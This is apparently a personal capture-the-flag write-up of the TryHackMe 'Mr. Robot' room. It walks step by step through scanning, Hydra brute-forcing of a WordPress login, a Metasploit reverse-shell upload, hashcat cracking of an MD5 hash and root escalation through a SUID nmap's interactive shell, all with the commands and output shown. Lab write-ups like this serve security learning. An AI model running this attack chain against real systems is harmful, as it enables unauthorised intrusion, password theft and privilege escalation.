---
date: 2023-12-22
modified: 2023-12-22
description: These notes are from a challenge I did @tryhackme called Mr. Robot.
tags:
- Tech
- Security
---

# Mr. Robot

These notes are from a challenge I did @[tryhackme](https://tryhackme.com) called [Mr. Robot](https://tryhackme.com/room/mrrobot).

## Flag 1

Let's have a look at the environment:

``` sh
IP="10.10.236.216"
nmap -sC -sV $IP
nikto -h $IP
```

Since there is a php based website served on port 80 and 443 via apache let us have a look at the available folders:

``` sh
gobuster dir -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt -u http://$IP:80
```

We can see a lot of folders and that there is a wordpress login page.

Further things we can check:

- View html/css/js source -> nothing special
- View links on page -> text, videos, nothing special (but cool theme)
- View robots.txt -> first flag :)

In the robots.txt we find the first key ($IP/key-1-of-3.txt) and a dictionary file (probably for wordpress login @ $IP/login).

## Flag 2

Let's download the dictionary file "fsocity.dic" and have a look:

``` sh
wget "http://$IP/fsocity.dic"
```

The file contains many duplicate entries. `uniq` removes adjacent duplicates only; `sort -u` removes duplicates throughout the list:

``` sh
sort -u fsocity.dic > uniqfsocity.dic
```

Verify the login endpoint (`/wp-login.php` here) and the exact failed-login messages before using Hydra. "Invalid" identifies an invalid username in the recorded response; a different response is only a candidate username, not a successful login.

``` sh
hydra -L uniqfsocity.dic -p something "$IP" http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=Invalid"
```

We find out the username "Elliot" is valid and abort hydra. Now let's use the same dictionary again to brute-force the password of Elliot. If a correct user logs in with an invalid password we can use "incorrect" as false trigger.

``` sh
hydra -l Elliot -P uniqfsocity.dic "$IP" http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=incorrect."
```

This unfortunately takes some time but after a while we get the correct password for Elliot: ER28-0652

With access to the wordpress backend we can start Metasploit to exploit wordpress for a reverse shell:

``` sh
msfdb init
msfconsole
```

In the Metasploit console (substitute the current target and VPN addresses):

``` text
db_nmap -sV 10.10.236.216
search wp
use exploit/unix/webapp/wp_admin_shell_upload
show options
set PASSWORD ER28-0652
set USERNAME Elliot
set RHOSTS 10.10.236.216
set TARGETURI /
set LHOST 10.9.193.173
set LPORT 6666
show options
exploit
```

The original attempt reported that WordPress was unavailable. Do not edit the installed module or comment out its `fail_with` checks: authentication and upload failures must remain visible. First verify `RHOSTS`, `RPORT`, `SSL`, `TARGETURI` and the credentials against the actual installation.

The [current WordPress helper](https://github.com/rapid7/metasploit-framework/blob/master/lib/msf/core/exploit/remote/http/wordpress/base.rb) supports the advanced `WPCHECK` option. If WordPress is confirmed reachable but only its fingerprint check fails, `set WPCHECK false` skips that check. It does **not** bypass failed authentication or plugin upload. Investigate those errors rather than suppressing them.

The following transcript records a later successful session; it does not establish which original check failed:
Now let's look around:

``` txt
meterpreter > ls
Listing: /home/robot
====================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100400/r--------  33    fil   2015-11-13 02:28:21 -0500  key-2-of-3.txt
100644/rw-r--r--  39    fil   2015-11-13 02:28:21 -0500  password.raw-md5
```

We see key 2 "key-2-of-3.txt" but can't access it. However, we can access "password.raw-md5":

``` txt
cat password.raw-md5
robot:c3fcd3d76192e4007dfb496cca67e13b
```

This looks like robot's password hash. `hash-identifier` offers candidates, not proof of the algorithm: 32 hexadecimal characters can represent several formats. The `password.raw-md5` filename and recovered password support raw MD5 here.

``` txt
hash-identifier c3fcd3d76192e4007dfb496cca67e13b

Possible Hashs:
[+] MD5
[+] Domain Cached Credentials - MD4(MD4(($pass)).(strtolower($username)))
```

Let's crack the MD5 hash with```hashcat``` using the rockyou password list.

``` sh
hashcat -m 0 c3fcd3d76192e4007dfb496cca67e13b /usr/share/wordlists/rockyou.txt
```

Historical output:

``` txt
Host memory required for this attack: 65 MB

Dictionary cache built:
* Filename..: /home/0xfab1/rockyou.txt
* Passwords.: 14344391
* Bytes.....: 139921497
* Keyspace..: 14344384
* Runtime...: 3 secs

c3fcd3d76192e4007dfb496cca67e13b:abcdefghijklmnopqrstuvwxyz

Session..........: hashcat
Status...........: Cracked
Hash.Name........: MD5
Hash.Target......: c3fcd3d76192e4007dfb496cca67e13b
Guess.Base.......: File (/home/0xfab1/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   313.5 kH/s (0.32ms) @ Accel:1024 Loops:1 Thr:1 Vec:16
Recovered........: 1/1 (100.00%) Digests
Progress.........: 40960/14344384 (0.29%)
Rejected.........: 0/40960 (0.00%)
Restore.Point....: 36864/14344384 (0.26%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidates.#1....: hockey5 -> loser69
```

The password for robot is abcdefghijklmnopqrstuvwxyz.
So back to the reverse shell and lets login as user "robot":

``` txt
meterpreter > shell
Process 2226 created.
Channel 4 created.
python -c 'import pty; pty.spawn("/bin/bash")'
daemon@linux:/home/robot$ su -l robot
su -l robot
Password: abcdefghijklmnopqrstuvwxyz
cat /home/robot/key-2-of-3.txt
```

We now have access to "key-2-of-3.txt".

## Flag 3

Now as robot let us have a look at what we are allowed to do:

``` sh
find / -user root -perm -4000 2>/dev/null
```

Recorded results:

``` txt
/bin/ping
/bin/umount
/bin/mount
/bin/ping6
/bin/su
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/sudo
/usr/local/bin/nmap
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
/usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
/usr/lib/pt_chown
```

The room's SUID binary `/usr/local/bin/nmap` is the historical version 3.81, which supports interactive shell commands. Modern Nmap no longer has this mode. Invoke that exact room binary from robot's shell:

``` sh
/usr/local/bin/nmap --interactive
```

Historical interactive session:

``` txt
Starting nmap V. 3.81 ( http://www.insecure.org/nmap/ )
Welcome to Interactive Mode -- press h <enter> for help
nmap> !sh
!sh
cd /root
ls
firstboot_done  key-3-of-3.txt
cat key-3-of-3.txt
```

And there we have flag 3.
